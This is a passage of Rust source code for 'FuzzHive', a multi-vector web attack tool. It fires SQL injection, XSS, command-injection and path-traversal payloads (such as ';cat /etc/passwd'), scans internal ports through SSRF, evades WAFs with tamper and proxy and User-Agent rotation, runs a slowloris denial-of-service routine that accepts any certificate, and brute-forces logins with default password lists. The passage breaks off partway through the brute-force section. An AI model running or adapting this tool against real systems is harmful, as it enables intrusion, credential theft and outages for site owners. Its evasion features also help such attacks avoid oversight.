// FuzzHive — multi-vector web HTTP fuzzing / bruteforce tool.
// FOR AUTHORIZED TESTING ONLY.
//
// Features: query/body/header/cookie/marker injection points, built-in and
// custom payload sets, SQLi (error + boolean), XSS reflection, command
// injection markers, LFI markers, SSRF via callback listener, directory
// disclosure, credential brute force, cookie jar, UA/proxy lists, WAF-bypass
// tamper, anti-CSRF token refresh, race-condition burst, slowloris, status
// filter, response saving, JSON/HTML reports.

use anyhow::{Context, Result};
use axum::{extract::State, http::Uri, routing::get, Router};
use clap::Parser;
use fuzzhive::report::{Finding, Report, Stats};
use fuzzhive::{config, detect, engine, jwt};
use regex::Regex;
use std::collections::BTreeSet;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use tokio::sync::Semaphore;
use tokio::task::JoinSet;

const GREEN: &str = "\x1b[32m";
const YELLOW: &str = "\x1b[33m";
const CYAN: &str = "\x1b[36m";
const RESET: &str = "\x1b[0m";

#[derive(Parser, Debug)]
#[command(name = "fuzzhive", version = "3.0.0",
          about = "Multi-vector web HTTP fuzzer (authorized testing only)")]
struct Args {
    /// Target URL ([INJECT] marks the injection point)
    #[arg(long, required_unless_present = "custom")]
    url: Option<String>,
    /// Raw HTTP request template file (^ or [INJECT] marks injection points)
    #[arg(long)]
    custom: Option<PathBuf>,
    #[arg(long, default_value = "GET")]
    method: String,
    #[arg(long)]
    data: Option<String>,
    /// Send JSON Accept/Content-Type headers
    #[arg(long = "json-headers")]
    json_headers: bool,
    /// Extra header "Name: value" (repeatable)
    #[arg(long = "header")]
    headers: Vec<String>,
    #[arg(long)]
    cookie: Option<String>,
    /// Cookie jar file (Netscape format or 'name=value; ...')
    #[arg(long = "cookie-jar")]
    cookie_jar: Option<PathBuf>,
    /// Header to inject into (repeatable)
    #[arg(long = "inject-header")]
    inject_headers: Vec<String>,
    /// Payload JSON config
    #[arg(long)]
    file: Option<PathBuf>,
    /// Extra payload applied to every technique (repeatable)
    #[arg(long)]
    payload: Vec<String>,
    /// Techniques: sqli,xss,cmdi,lfi,ssrf,ssti,redirect,crlf,ldap,xpath
    #[arg(long, default_value = "sqli,xss,cmdi,lfi,ssrf")]
    tech: String,
    /// Add time-based blind SQLi probes (SLEEP/WAITFOR/pg_sleep)
    #[arg(long = "time-sqli")]
    time_sqli: bool,
    /// SSRF internal port scan through the injection point
    #[arg(long = "ssrf-scan")]
    ssrf_scan: bool,
    /// Ports for --ssrf-scan
    #[arg(long = "ssrf-ports", default_value = "22,80,443,3306,5432,6379,8080,18111")]
    ssrf_ports: String,
    /// Analyze a JWT offline (alg=none, weak HS256 secret, expiry)
    #[arg(long)]
    jwt: Option<String>,
    /// Directory disclosure scan
    #[arg(long)]
    dir: bool,
    #[arg(long = "dir-list")]
    dir_list: Option<PathBuf>,
    /// Credential brute force
    #[arg(long)]
    brute: bool,
    #[arg(long = "user-list")]
    user_list: Option<PathBuf>,
    #[arg(long = "pass-list")]
    pass_list: Option<PathBuf>,
    #[arg(long = "brute-data", default_value = "username=[USER]&password=[PASS]")]
    brute_data: String,
    #[arg(long, default_value_t = 10)]
    workers: usize,
    #[arg(long = "delay-ms", default_value_t = 0)]
    delay_ms: u64,
    #[arg(long, default_value_t = 10)]
    timeout: u64,
    /// PEM CA certificate to trust
    #[arg(long = "ca-certificate")]
    ca_certificate: Option<PathBuf>,
    /// TLS version: 4/5 (floored to 1.2), 6 = TLS 1.2, 7 = TLS 1.3
    #[arg(long = "ssl-version")]
    ssl_version: Option<u32>,
    #[arg(long, default_value_t = 1)]
    retries: usize,
    /// Proxy URL (repeatable; round-robin)
    #[arg(long)]
    proxy: Vec<String>,
    /// File with one proxy per line
    #[arg(long = "proxy-list")]
    proxy_list: Option<PathBuf>,
    /// Pick a random proxy per request instead of round-robin
    #[arg(long = "proxy-rand")]
    proxy_rand: bool,
    /// Random User-Agent per request
    #[arg(long = "random-agent")]
    random_agent: bool,
    /// Single custom User-Agent
    #[arg(long = "user-agent")]
    user_agent: Option<String>,
    /// File with one User-Agent per line
    #[arg(long = "useragent-list")]
    useragent_list: Option<PathBuf>,
    /// Regex with a capture group for the anti-CSRF token
    #[arg(long = "csrf-regex")]
    csrf_regex: Option<String>,
    /// Anti-CSRF hidden input name (builds the regex)
    #[arg(long = "token-name")]
    token_name: Option<String>,
    /// URL to fetch the anti-CSRF token from (default: the target URL)
    #[arg(long = "token-url")]
    token_url: Option<String>,
    /// WAF-bypass tamper: none|randomcase|urlencode|sqlcomment|space2comment|xsshex
    #[arg(long)]
    tamper: Option<String>,
    /// Auto-detect a WAF with benign-vs-attack probes before scanning;
    /// when one is found and no --tamper was given, a default tamper is applied
    #[arg(long = "waf-detect")]
    waf_detect: bool,
    /// SSRF callback base URL (e.g. http://127.0.0.1:18110)
    #[arg(long)]
    callback: Option<String>,
    /// Run a local callback listener
    #[arg(long = "listen-callback")]
    listen_callback: bool,
    #[arg(long = "callback-port", default_value_t = 18110)]
    callback_port: u16,
    /// Extra detection strings file (one per line)
    #[arg(long = "match")]
    match_file: Option<PathBuf>,
    /// Extra detection regexes file (one per line)
    #[arg(long = "find-regex-list")]
    find_regex_list: Option<PathBuf>,
    /// Only report findings with these status codes
    #[arg(long)]
    status: Option<String>,
    /// Save the response body of each finding into this directory
    #[arg(long = "save-response")]
    save_response: Option<PathBuf>,
    /// Write a log of the findings
    #[arg(long)]
    log: Option<PathBuf>,
    /// Race-condition burst (synchronized requests)
    #[arg(long)]
    race: bool,
    /// Slowloris keep-alive test
    #[arg(long)]
    slowloris: bool,
    #[arg(long = "slowloris-time", default_value_t = 10)]
    slowloris_time: u64,
    #[arg(long = "json-out")]
    json_out: Option<PathBuf>,
    #[arg(long = "html-out")]
    html_out: Option<PathBuf>,
    #[arg(long)]
    limit: Option<usize>,
    #[arg(long)]
    verbose: bool,
}

fn seed() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(1)
        ^ ((std::process::id() as u64) << 32)
}

fn rand_hex(s: &mut u64) -> String {
    *s ^= *s << 13;
    *s ^= *s >> 7;
    *s ^= *s << 17;
    format!("{:x}", *s & 0xFFFF_FFFF)
}

fn read_list(path: &Option<PathBuf>, defaults: &[&str]) -> Result<Vec<String>> {
    match path {
        Some(p) => Ok(std::fs::read_to_string(p)?
            .lines()
            .map(|l| l.trim().to_string())
            .filter(|l| !l.is_empty() && !l.starts_with('#'))
            .collect()),
        None => Ok(defaults.iter().map(|s| s.to_string()).collect()),
    }
}

/// Record a finding honouring --status / --save-response / --log.
fn record(
    findings: &mut Vec<Finding>,
    log: &mut Vec<String>,
    f: Finding,
    status_filter: &Option<Vec<u16>>,
    save_dir: &Option<PathBuf>,
    body: &str,
) {
    if let Some(list) = status_filter {
        if !list.contains(&f.status) {
            return;
        }
    }
    if let Some(dir) = save_dir {
        let _ = std::fs::create_dir_all(dir);
        let name = format!("{}-{}-{}.txt", f.tech, f.status, findings.len());
        let _ = std::fs::write(dir.join(name), body);
    }
    log.push(format!("{} {} -> {} ({})", f.tech, f.point, f.evidence, f.payload));
    findings.push(f);
}

#[derive(Clone)]
struct CbState {
    hits: Arc<Mutex<Vec<String>>>,
}

async fn cb_handler(State(st): State<CbState>, uri: Uri) -> &'static str {
    if let Ok(mut h) = st.hits.lock() {
        h.push(uri.path().to_string());
    }
    "ok"
}

async fn start_callback(port: u16) -> Arc<Mutex<Vec<String>>> {
    let hits = Arc::new(Mutex::new(Vec::new()));
    let app = Router::new()
        .fallback(get(cb_handler))
        .with_state(CbState { hits: hits.clone() });
    tokio::spawn(async move {
        if let Ok(l) = tokio::net::TcpListener::bind(("127.0.0.1", port)).await {
            let _ = axum::serve(l, app).await;
        }
    });
    tokio::time::sleep(std::time::Duration::from_millis(300)).await;
    hits
}

async fn race_test(
    clients: Arc<engine::Clients>,
    opts: Arc<engine::Options>,
    point: engine::Point,
    n: usize,
) -> Vec<(u16, usize, u128)> {
    let barrier = Arc::new(tokio::sync::Barrier::new(n));
    let mut set = JoinSet::new();
    for _ in 0..n {
        let barrier = barrier.clone();
        let clients = clients.clone();
        let opts = opts.clone();
        let point = point.clone();
        set.spawn(async move {
            barrier.wait().await;
            match engine::send(&clients, &opts, &point, "race", None).await {
                Ok(r) => (r.status, r.len, r.elapsed_ms),
                Err(_) => (0, 0, 0),
            }
        });
    }
    let mut out = Vec::new();
    while let Some(j) = set.join_next().await {
        if let Ok(v) = j {
            out.push(v);
        }
    }
    out
}

enum SlowConn {
    Plain(tokio::net::TcpStream),
    Tls(tokio_rustls::client::TlsStream<tokio::net::TcpStream>),
}

/// Slowloris only holds sockets open; like the old native-tls setup it
/// accepts any certificate, so the probe also works against self-signed
/// targets. Signature verification keeps its rustls defaults.
#[derive(Debug)]
struct AcceptAnyCert;

impl rustls::client::ServerCertVerifier for AcceptAnyCert {
    fn verify_server_cert(
        &self,
        _end_entity: &rustls::Certificate,
        _intermediates: &[rustls::Certificate],
        _server_name: &rustls::ServerName,
        _scts: &mut dyn Iterator<Item = &[u8]>,
        _ocsp_response: &[u8],
        _now: std::time::SystemTime,
    ) -> Result<rustls::client::ServerCertVerified, rustls::Error> {
        Ok(rustls::client::ServerCertVerified::assertion())
    }
}

async fn slow_write(c: &mut SlowConn, data: &[u8]) -> bool {
    use tokio::io::AsyncWriteExt;
    match c {
        SlowConn::Plain(s) => s.write_all(data).await.is_ok(),
        SlowConn::Tls(s) => s.write_all(data).await.is_ok(),
    }
}

/// Slowloris over plain HTTP or HTTPS. For HTTPS the TLS handshake is
/// completed per connection (invalid certs accepted, like the main engine
/// transport default), then partial HTTP headers are trickled inside the
/// TLS stream so the server holds the connection exactly as with HTTP.
/// Returns the number of connections still writable at the deadline.
async fn slowloris(url: &str, seconds: u64, n: usize) -> Result<usize> {
    let (tls, rest) = if let Some(r) = url.strip_prefix("https://") {
        (true, r)
    } else if let Some(r) = url.strip_prefix("http://") {
        (false, r)
    } else {
        anyhow::bail!("slowloris needs an http:// or https:// URL");
    };
    let rest = rest.split('#').next().unwrap_or(rest);
    let rest = match rest.find('@') {
        Some(at) if !rest[..at].contains('/') => &rest[at + 1..],
        _ => rest,
    };
    let (hostport, path) = match rest.split_once('/') {
        Some((h, p)) => (h.to_string(), format!("/{}", p)),
        None => (rest.to_string(), "/".to_string()),
    };
    let (host_only, explicit_port): (String, Option<u16>) = if let Some(stripped) = hostport.strip_prefix('[') {
        match stripped.find(']') {
            Some(end) => {
                let after = &stripped[end + 1..];
                (stripped[..end].to_string(), after.strip_prefix(':').and_then(|p| p.parse().ok()))
            }
            None => (hostport.clone(), None),
        }
    } else if hostport.matches(':').count() == 1 {
        match hostport.split_once(':') {
            Some((h, p)) => (h.to_string(), p.parse().ok()),
            None => (hostport.clone(), None),
        }
    } else {
        (hostport.clone(), None)
    };
    let port = explicit_port.unwrap_or(if tls { 443 } else { 80 });
    let connect_addr = if host_only.contains(':') && !hostport.starts_with('[') {
        format!("[{}]:{}", host_only, port)
    } else {
        format!("{}:{}", host_only, port)
    };

    let connector: Option<tokio_rustls::TlsConnector> = if tls {
        let mut cfg = rustls::ClientConfig::builder()
            .with_safe_defaults()
            .with_custom_certificate_verifier(std::sync::Arc::new(AcceptAnyCert))
            .with_no_client_auth();
        cfg.enable_sni = true;
        Some(tokio_rustls::TlsConnector::from(std::sync::Arc::new(cfg)))
    } else {
        None
    };
    let server_name: rustls::ServerName = match host_only.as_str().try_into() {
        Ok(n) => n,
        Err(_) => "localhost".try_into()?,
    };

    let first_line = format!(
        "GET {} HTTP/1.1\r\nHost: {}\r\nUser-Agent: fuzzhive\r\nX-Pad: {}\r\n",
        path, hostport, "a".repeat(64)
    );
    let mut conns: Vec<SlowConn> = Vec::new();
    for _ in 0..n {
        let tcp = match tokio::net::TcpStream::connect(&connect_addr).await {
            Ok(s) => s,
            Err(_) => continue,
        };
        let mut conn = match &connector {
            Some(c) => match c.connect(server_name.clone(), tcp).await {
                Ok(s) => SlowConn::Tls(s),
                Err(_) => continue,
            },
            None => SlowConn::Plain(tcp),
        };
        if slow_write(&mut conn, first_line.as_bytes()).await {
            conns.push(conn);
        }
    }

    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(seconds);
    while std::time::Instant::now() < deadline {
        for c in conns.iter_mut() {
            let _ = slow_write(c, b"X-Keep: 1\r\n").await;
        }
        tokio::time::sleep(std::time::Duration::from_secs(1)).await;
    }
    let mut held = 0usize;
    for c in conns.iter_mut() {
        if slow_write(c, b"X-Keep: done\r\n").await {
            held += 1;
        }
    }
    Ok(held)
}

#[tokio::main]
async fn main() -> Result<()> {
    let args = Args::parse();

    let payloads = config::load_payloads(args.file.as_deref())?;
    let techs = config::selected_techs(&args.tech);

    let mut headers: Vec<(String, String)> = Vec::new();
    for h in &args.headers {
        match h.split_once(':') {
            Some((k, v)) => headers.push((k.trim().to_string(), v.trim().to_string())),
            None => anyhow::bail!("invalid --header '{}' (expected 'Name: value')", h),
        }
    }

    let mut proxies = args.proxy.clone();
    if let Some(p) = &args.proxy_list {
        for line in std::fs::read_to_string(p)?.lines() {
            let l = line.trim();
            if !l.is_empty() && !l.starts_with('#') {
                proxies.push(l.to_string());
            }
        }
    }
    let useragents: Vec<String> = match &args.useragent_list {
        Some(p) => std::fs::read_to_string(p)?
            .lines().map(|l| l.trim().to_string()).filter(|l| !l.is_empty()).collect(),
        None => Vec::new(),
    };
    let csrf_regex = args.csrf_regex.clone().or_else(|| {
        args.token_name
            .as_ref()
            .map(|n| format!("name=\"{}\"[^>]*value=\"([^\"]+)\"", n))
    });
    let mut tamper = args.tamper.clone().unwrap_or_default();

    // ---- raw HTTP request template (--custom) ----
    let mut url = args.url.clone();
    let mut method = args.method.clone();
    let mut data = args.data.clone();
    let mut template_marker = false;
    if let Some(path) = &args.custom {
        let text = std::fs::read_to_string(path)
            .with_context(|| format!("cannot read custom request {}", path.display()))?;
        let raw = engine::parse_raw_request(&text)?;
        url = Some(engine::template_url(&raw, url.as_deref())?);
        method = raw.method;
        if !raw.body.is_empty() {
            data = Some(raw.body);
        }
        // Template headers are the base; explicit --header entries override.
        let mut merged = raw.headers;
        for (k, v) in headers.drain(..) {
            if let Some(existing) = merged.iter_mut().find(|(hk, _)| hk.eq_ignore_ascii_case(&k)) {
                existing.1 = v;
            } else {
                merged.push((k, v));
            }
        }
        headers = merged;
        template_marker = true;
    }
    let url = url.context("--url is required unless --custom provides one")?;

    println!("{}FuzzHive{} 3.0  target: {}", CYAN, RESET, url);

    let mut opts = engine::Options {
        url,
        method,
        data,
        headers,
        cookie: args.cookie.clone(),
        inject_headers: args.inject_headers.clone(),
        workers: args.workers,
        delay_ms: args.delay_ms,
        timeout_s: args.timeout,
        proxies,
        random_agent: args.random_agent,
        useragent_list: useragents,
        csrf_regex,
        retries: args.retries,
        tamper: Some(tamper.clone()),
        json_headers: args.json_headers,
        user_agent: args.user_agent.clone(),
        ca_certificate: args.ca_certificate.clone(),
        ssl_version: args.ssl_version,
        proxy_random: args.proxy_rand,
        token_url: args.token_url.clone(),
        template_marker,
    };

    let clients = Arc::new(engine::Clients::build(&opts)?);
    if let Some(jar) = &args.cookie_jar {
        let text = std::fs::read_to_string(jar)
            .with_context(|| format!("cannot read cookie jar {}", jar.display()))?;
        let pairs = engine::parse_cookie_jar(&text);
        println!("[*] cookie jar: {} cookie(s) loaded", pairs.len());
        clients.load_jar(pairs);
    }
    let points = engine::injection_points(&opts);
    println!("[*] injection point(s): {}",
             points.iter().map(|p| p.describe()).collect::<Vec<_>>().join(", "));

    let mut rng = seed();
    let marker = format!("fuzzhivemark{}", rand_hex(&mut rng));
    let cb_token = format!("ssrf{}", rand_hex(&mut rng));
    let callback_url = args.callback.as_ref()
        .map(|c| format!("{}/{}", c.trim_end_matches('/'), cb_token));
    let hits = if args.listen_callback {
        Some(start_callback(args.callback_port).await)
    } else {
        None
    };

    let status_filter: Option<Vec<u16>> = args.status.as_ref().map(|s| {
        s.split(',').filter_map(|x| x.trim().parse().ok()).collect()
    });
    let match_list: Arc<Vec<String>> = Arc::new(match &args.match_file {
        Some(p) => std::fs::read_to_string(p)?
            .lines().map(|l| l.trim().to_string()).filter(|l| !l.is_empty() && !l.starts_with('#')).collect(),
        None => Vec::new(),
    });
    let regex_list: Arc<Vec<Regex>> = Arc::new(match &args.find_regex_list {
        Some(p) => std::fs::read_to_string(p)?
            .lines()
            .map(|l| l.trim())
            .filter(|l| !l.is_empty() && !l.starts_with('#'))
            .map(|l| Regex::new(l).with_context(|| format!("invalid regex '{}'", l)))
            .collect::<Result<Vec<_>>>()?,
        None => Vec::new(),
    });

    let mut report = Report::new(&opts.url);
    let mut log: Vec<String> = Vec::new();

    println!("[*] baseline request ...");
    let baseline_resp: Option<engine::RespInfo> = match engine::send_url(&clients, &opts, &opts.url).await {
        Ok(b) => {
            println!("[*] baseline: {} ({} bytes, {} ms)", b.status, b.len, b.elapsed_ms);
            Some(b)
        }
        Err(e) => {
            println!("[!] baseline failed: {}", e);
            None
        }
    };

    // ---- WAF auto-detection (opt-in): benign baseline vs attack probes ----
    let mut waf_finding: Option<Finding> = None;
    if args.waf_detect {
        match &baseline_resp {
            Some(benign) => {
                let probes_def: [(&str, &str); 4] = [
                    ("id", "1' OR '1'='1' --"),
                    ("q", "<script>alert(1)</script>"),
                    ("file", "../../../../etc/passwd"),
                    ("cmd", ";cat /etc/passwd"),
                ];
                let mut probe_resps: Vec<engine::RespInfo> = Vec::new();
                let mut first_blocked_status: u16 = 0;
                for (name, value) in probes_def {
                    let v = config::pct_encode(value);
                    let base = opts.url.split('#').next().unwrap_or(&opts.url);
                    let probe_url = if base.contains("[INJECT]") {
                        base.replace("[INJECT]", &v)
                    } else if base.contains('?') {
                        format!("{}&{}={}", base, name, v)
                    } else {
                        format!("{}?{}={}", base, name, v)
                    };
                    if let Ok(r) = engine::send_url(&clients, &opts, &probe_url).await {
                        if r.status >= 400 && benign.status < 400 && first_blocked_status == 0 {
                            first_blocked_status = r.status;
                        }
                        probe_resps.push(r);
                    }
                }
                let verdict = detect::analyze_waf(benign, &probe_resps);
                if verdict.detected {
                    let vendor = verdict.vendor.clone().unwrap_or_else(|| "generic WAF".to_string());
                    println!("{}[WAF]{} detected: {} ({} of {} probe(s) blocked)",
                             YELLOW, RESET, vendor, verdict.blocked_probes, verdict.total_probes);
                    for ev in &verdict.evidence {
                        println!("    {}", ev);
                    }
                    if tamper.is_empty() {
                        tamper = "randomcase".to_string();
                        println!("[WAF] no --tamper given: auto-applied 'randomcase' (override with --tamper)");
                    }
                    opts.tamper = Some(tamper.clone());
                    waf_finding = Some(Finding {
                        tech: "waf".into(),
                        point: "waf-detection".into(),
                        url: opts.url.clone(),
                        method: "GET".into(),
                        payload: "benign-vs-attack probes".into(),
                        evidence: format!("{}: {}", vendor, verdict.evidence.join("; ")),
                        status: first_blocked_status,
                        length: 0,
                    });
                } else {
                    println!("[WAF] not detected ({} probe(s) run, none blocked)", verdict.total_probes);
                }
            }
            None => println!("[WAF] detection skipped: baseline request failed"),
        }
    }

    // ---- build probe jobs ----
    let mut jobs: Vec<(engine::Point, String, String)> = Vec::new();
    for point in &points {
        for tech in &techs {
            if let Some(list) = payloads.get(tech) {
                for p in list {
                    let rendered = p
                        .replace("{MARKER}", &marker)
                        .replace("{CALLBACK}", callback_url.as_deref().unwrap_or("http://127.0.0.1:1"));
                    jobs.push((point.clone(), config::apply_tamper(&tamper, &rendered), tech.clone()));
                }
            }
            for cp in &args.payload {
                jobs.push((point.clone(), config::apply_tamper(&tamper, cp), tech.clone()));
            }
        }
    }
    if let Some(lim) = args.limit {
        jobs.truncate(lim);
    }
    println!("[*] {} probe(s) queued with {} worker(s)", jobs.len(), opts.workers);

    // ---- execute probes ----
    let opts = Arc::new(opts);
    let sem = Arc::new(Semaphore::new(args.workers.max(1)));
    let mut set = JoinSet::new();
    for (point, payload, tech) in jobs {
        let clients = clients.clone();
        let opts = opts.clone();
        let sem = sem.clone();
        let marker = marker.clone();
        let match_list = match_list.clone();
        set.spawn(async move {
            let _permit = sem.acquire().await;
            let token = if opts.csrf_regex.is_some() {
                engine::fetch_csrf(&clients, &opts).await
            } else {
                None
            };
            let res = engine::send(&clients, &opts, &point, &payload, token.as_deref()).await;
            (tech, point, payload, marker, match_list, res)
        });
    }

    let mut findings: Vec<Finding> = Vec::new();
    if let Some(f) = waf_finding {
        record(&mut findings, &mut log, f, &status_filter, &args.save_response, "");
    }

    // ---- JWT analysis (offline) ----
    if let Some(tok) = &args.jwt {
        let (h, p) = jwt::describe(tok);
        println!("[JWT] header : {}", h.replace('\n', " "));
        println!("[JWT] payload: {}", p.replace('\n', " "));
        for issue in jwt::analyze(tok) {
            println!("[JWT] {:<6} {} ({})", issue.severity.to_uppercase(), issue.kind, issue.evidence);
            let fd = Finding {
                tech: "jwt".into(),
                point: "token".into(),
                url: opts.url.clone(),
                method: opts.method.clone(),
                payload: issue.kind.clone(),
                evidence: issue.evidence.clone(),
                status: 0,
                length: 0,
            };
            record(&mut findings, &mut log, fd, &status_filter, &args.save_response, "");
        }
    }
    let mut probes = 0usize;
    let mut errors = 0usize;
    while let Some(joined) = set.join_next().await {
        let (tech, point, payload, marker, match_list, res) = match joined {
            Ok(v) => v,
            Err(_) => continue,
        };
        probes += 1;
        let r = match res {
            Ok(r) => r,
            Err(e) => {
                errors += 1;
                if args.verbose {
                    println!("[!] {} {}: {}", tech, point.describe(), e);
                }
                continue;
            }
        };
        if args.verbose {
            println!("[.] {} {} -> {} ({} bytes)", tech, point.describe(), r.status, r.len);
        }

        // The response minus our own payload echoed back: markers surviving
        // this were produced by the target, not copied from the request.
        let clean = detect::strip_reflections(&r.body, &payload);
        let clean_norm = detect::strip_reflections_norm(&r.body, &payload);
        let mut hit: Option<String> = None;
        match tech.as_str() {
            "xss" => {
                if let Some(ctx) = detect::xss_context(&r.headers, &r.body, &payload) {
                    hit = Some(format!("payload reflected in {} context", ctx));
                }
            }
            "sqli" => {
                if let Some(sig) = detect::find_sql_error(&clean) {
                    hit = Some(format!("SQL error signature: {}", sig));
                }
            }
            "cmdi" => {
                if detect::marker_executed(&r.body, &payload, &marker) {
                    hit = Some(format!("command marker echoed: {}", marker));
                }
            }
            "lfi" => {
                if let Some(m) = detect::find_lfi_marker(&clean) {
                    hit = Some(format!("file content marker: {}", m));
                } else if let Some(m) = detect::lfi_encoded_marker(&clean) {
                    hit = Some(format!("base64-encoded file content: {}", m));
                }
            }
            "ssrf" => {
                if let Some(sig) = detect::metadata_signature(&clean_norm) {
                    hit = Some(format!("internal metadata disclosed: {}", sig));
                } else if let Some(m) = detect::find_lfi_marker(&clean_norm) {
                    hit = Some(format!("internal file disclosed: {}", m));
                }
            }
            "ssti" => {
                if let Some(v) = detect::ssti_eval(&clean, &payload) {
                    hit = Some(format!("template evaluated to {}", v));
                }
            }
            "redirect" => {
                if let Some(loc) = detect::redirect_target(&r.headers, config::REDIRECT_CANARY) {
                    hit = Some(format!("open redirect Location: {}", loc));
                }
            }
            "crlf" => {
                if let Some(h) = detect::crlf_injected(&r.headers, &marker) {
                    hit = Some(format!("header injected: {}", h));
                }
            }
            "ldap" => {
                if let Some(sig) = detect::find_ldap_error(&clean) {
                    hit = Some(format!("LDAP error signature: {}", sig));
                }
            }
            "xpath" => {
                if let Some(sig) = detect::find_xpath_error(&clean) {
                    hit = Some(format!("XPath error signature: {}", sig));
                }
            }
            _ => {}
        }
        for m in match_list.iter() {
            if hit.is_none() && r.body.contains(m.as_str()) {
                hit = Some(format!("matched string '{}'", m));
            }
        }
        for re in regex_list.iter() {
            if hit.is_none() && re.is_match(&r.body) {
                hit = Some(format!("matched regex '{}'", re.as_str()));
            }
        }
        if let Some(ev) = hit {
            let short: String = payload.chars().take(60).collect();
            println!("{}[VULN]{} {:<5} {} -> {}  ({})",
                     GREEN, RESET, tech, point.describe(), ev, short);
            let f = Finding {
                tech: tech.clone(),
                point: point.describe(),
                url: opts.url.clone(),
                method: opts.method.clone(),
                payload: payload.clone(),
                evidence: ev,
                status: r.status,
                length: r.len,
            };
            record(&mut findings, &mut log, f, &status_filter, &args.save_response, &r.body);
        }
    }

    // ---- boolean-based SQLi ----
    if techs.iter().any(|t| t == "sqli") {
        for point in &points {
            let t = engine::send(&clients, &opts, point, "' AND '1'='1", None).await;
            let f = engine::send(&clients, &opts, point, "' AND '1'='2", None).await;
            if let (Ok(t), Ok(f)) = (t, f) {
                if detect::boolean_diff(t.len, f.len, t.status, f.status, 10) {
                    println!("{}[VULN]{} sqli  {} -> boolean-based difference (true={} false={})",
                             GREEN, RESET, point.describe(), t.len, f.len);
                    let fd = Finding {
                        tech: "sqli".into(),
                        point: point.describe(),
                        url: opts.url.clone(),
                        method: opts.method.clone(),
                        payload: "' AND '1'='1 / ' AND '1'='2".into(),
                        evidence: format!("boolean difference true={} false={}", t.len, f.len),
                        status: t.status,
                        length: t.len,
                    };
                    record(&mut findings, &mut log, fd, &status_filter, &args.save_response, &t.body);
                }
            }
        }
    }

    // ---- time-based blind SQLi ----
    if args.time_sqli && techs.iter().any(|t| t == "sqli") {
        for point in &points {
            let base = engine::send(&clients, &opts, point, "1", None)
                .await
                .map(|r| r.elapsed_ms)
                .unwrap_or(0);
            for (dbms, payload, sleep_ms) in config::TIME_SQLI {
                match engine::send(&clients, &opts, point, payload, None).await {
                    Ok(r) if detect::time_delay(base, r.elapsed_ms, *sleep_ms as u128) => {
                        println!("{}[VULN]{} sqli  {} -> time-based blind ({}): {} ms vs {} ms baseline",
                                 GREEN, RESET, point.describe(), dbms, r.elapsed_ms, base);
                        let fd = Finding {
                            tech: "sqli".into(),
                            point: point.describe(),
                            url: opts.url.clone(),
                            method: opts.method.clone(),
                            payload: payload.to_string(),
                            evidence: format!("time-based ({}) {} ms vs {} ms baseline", dbms, r.elapsed_ms, base),
                            status: r.status,
                            length: r.len,
                        };
                        record(&mut findings, &mut log, fd, &status_filter, &args.save_response, &r.body);
                        break;
                    }
                    _ => {}
                }
            }
        }
    }

    // ---- UNION-based SQLi (column sweep) ----
    if techs.iter().any(|t| t == "sqli") {
        let umarker = format!("fuzzhiveunion{}", rand_hex(&mut rng));
        for point in &points {
            for (cols, payload) in config::union_payloads(&umarker, 5) {
                if let Ok(r) = engine::send(&clients, &opts, point, &payload, None).await {
                    // Only the evaluated union output counts, not an echo of
                    // the payload that carries the marker.
                    if detect::strip_reflections_norm(&r.body, &payload).contains(&umarker) {
                        println!("{}[VULN]{} sqli  {} -> union-based ({}-column query)", GREEN, RESET, point.describe(), cols);
                        let fd = Finding {
                            tech: "sqli".into(),
                            point: point.describe(),
                            url: opts.url.clone(),
                            method: opts.method.clone(),
                            payload: payload.clone(),
                            evidence: format!("union marker echoed with {} column(s)", cols),
                            status: r.status,
                            length: r.len,
                        };
                        record(&mut findings, &mut log, fd, &status_filter, &args.save_response, &r.body);
                        break;
                    }
                }
            }
        }
    }

    // ---- SSRF via callback ----
    if let (Some(h), Some(cb)) = (&hits, &callback_url) {
        let found = h.lock().map(|x| x.iter().any(|p| p.contains(&cb_token))).unwrap_or(false);
        if found {
            println!("{}[VULN]{} ssrf  callback -> server received the request", GREEN, RESET);
            let fd = Finding {
                tech: "ssrf".into(),
                point: "callback".into(),
                url: opts.url.clone(),
                method: opts.method.clone(),
                payload: cb.clone(),
                evidence: "callback server received the injected request".into(),
                status: 0,
                length: 0,
            };
            record(&mut findings, &mut log, fd, &status_filter, &args.save_response, "");
        } else {
            println!("[*] ssrf: no callback received");
        }
    }

    // ---- SSRF internal port scan ----
    if args.ssrf_scan {
        let ports: Vec<u16> = args
            .ssrf_ports
            .split(',')
            .filter_map(|p| p.trim().parse().ok())
            .collect();
        for point in &points {
            let mut open: Vec<u16> = Vec::new();
            for port in &ports {
                let target = format!("http://127.0.0.1:{}/", port);
                if let Ok(r) = engine::send(&clients, &opts, point, &target, None).await {
                    if !r.body.trim_start().to_lowercase().starts_with("error") {
                        open.push(*port);
                    }
                }
            }
            if !open.is_empty() {
                println!("{}[VULN]{} ssrf  {} -> internal port(s) reachable: {:?}",
                         GREEN, RESET, point.describe(), open);
                let fd = Finding {
                    tech: "ssrf".into(),
                    point: point.describe(),
                    url: opts.url.clone(),
                    method: opts.method.clone(),
                    payload: "http://127.0.0.1:<port>/".into(),
                    evidence: format!("open port(s): {:?}", open),
                    status: 0,
                    length: 0,
                };
                record(&mut findings, &mut log, fd, &status_filter, &args.save_response, "");
            }
        }
    }

    // ---- directory disclosure ----
    let mut dirs = 0usize;
    if args.dir {
        let default_dirs: Vec<&str> = payloads.get("dir")
            .map(|v| v.iter().map(|s| s.as_str()).collect())
            .unwrap_or_default();
        let words = read_list(&args.dir_list, &default_dirs)?;
        let base = opts.url.trim_end_matches('/').to_string();
        for w in words {
            let u = format!("{}/{}", base, w);
            if let Ok(r) = engine::send_url(&clients, &opts, &u).await {
                if matches!(r.status, 200 | 301 | 302 | 401 | 403) {
                    println!("{}[DIR ]{} {} -> {}", YELLOW, RESET, u, r.status);
                    let fd = Finding {
                        tech: "dir".into(),
                        point: "path".into(),
                        url: u.clone(),
                        method: "GET".into(),
                        payload: w.clone(),
                        evidence: format!("HTTP {}", r.status),
                        status: r.status,
                        length: r.len,
                    };
                    record(&mut findings, &mut log, fd, &status_filter, &args.save_response, &r.body);
                    dirs += 1;
                }
            }
        }
        println!("[*] directory disclosure: {} hit(s)", dirs);
    }

    // ---- credential brute force ----
    let mut creds = 0usize;
    if args.brute {
        let users = read_list(&args.user_list, &["admin", "root", "user"])?;
        let passes = read_list(&args.pass_list, &["admin", "password", "123456", "cisco"])?;
        let fail_body = args.brute_data.replace("[USER]", "nosuchuser").replace("[PASS]", "wrongpass");
